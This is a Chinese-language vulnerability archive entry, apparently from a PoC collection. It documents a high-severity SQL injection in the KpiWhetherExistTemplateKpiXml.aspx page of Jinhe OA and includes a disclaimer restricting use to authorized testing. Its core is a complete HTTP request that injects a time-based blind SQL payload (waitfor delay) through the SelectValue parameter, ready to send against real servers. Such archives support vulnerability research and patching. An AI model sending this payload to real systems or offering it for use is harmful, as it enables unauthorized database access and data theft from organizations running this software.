---
title: 金和OA KpiWhetherExistTemplateKpiXml.aspx SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: 金和
product: 金和OA
published: '2025-10-31'
poc: Public
language: http
source: https://vip.vulbox.com/detail/1984149408316526592
biupoc_url: https://poc.biu.life/ti/jdQ7Lz_SebJqF7tHxSb_z0IL7RgU2p1-t37b69f8wCI6IzXoPQu28K0PuY0jJ2y7ykNJB12OQAxA7mj6uALjPD2RFrr0xrtlrtdNWKYJpZu-_7c
references:
- https://mrxn.net/jswz/jhsoft-KpiWhetherExistTemplateKpiXml-sqli.html
- https://mrxn.net/record/202510
- https://zhousa.com/archives/90731.html
---

# 金和OA KpiWhetherExistTemplateKpiXml.aspx SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/jdQ7Lz_SebJqF7tHxSb_z0IL7RgU2p1-t37b69f8wCI6IzXoPQu28K0PuY0jJ2y7ykNJB12OQAxA7mj6uALjPD2RFrr0xrtlrtdNWKYJpZu-_7c) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：金和OA
- **收录日期**：2025-10-31
- **PoC 状态**：Public

## 描述

金和OA KpiWhetherExistTemplateKpiXml.aspx SQL注入漏洞

## PoC

```http
GET /c6/Jhsoft.Web.Appraise/KpiWhetherExistTemplateKpiXml.aspx/?SelectValue=1%29%29waitfor+delay%270%3A0%3A8%27-- HTTP/1.1
Host: 
Accept-Encoding: gzip
Connection: keep-alive
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_10_1) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/37.0.2062.124 Safari/537.36
```

独立文件：[`pocs/2025/2025_金和oa-kpiwhetherexisttemplatekpixml-aspx-sql注入漏洞.http`](../../pocs/2025/2025_金和oa-kpiwhetherexisttemplatekpixml-aspx-sql注入漏洞.http)


## 参考链接

- 来源：https://vip.vulbox.com/detail/1984149408316526592
- https://mrxn.net/jswz/jhsoft-KpiWhetherExistTemplateKpiXml-sqli.html
- https://mrxn.net/record/202510
- https://zhousa.com/archives/90731.html
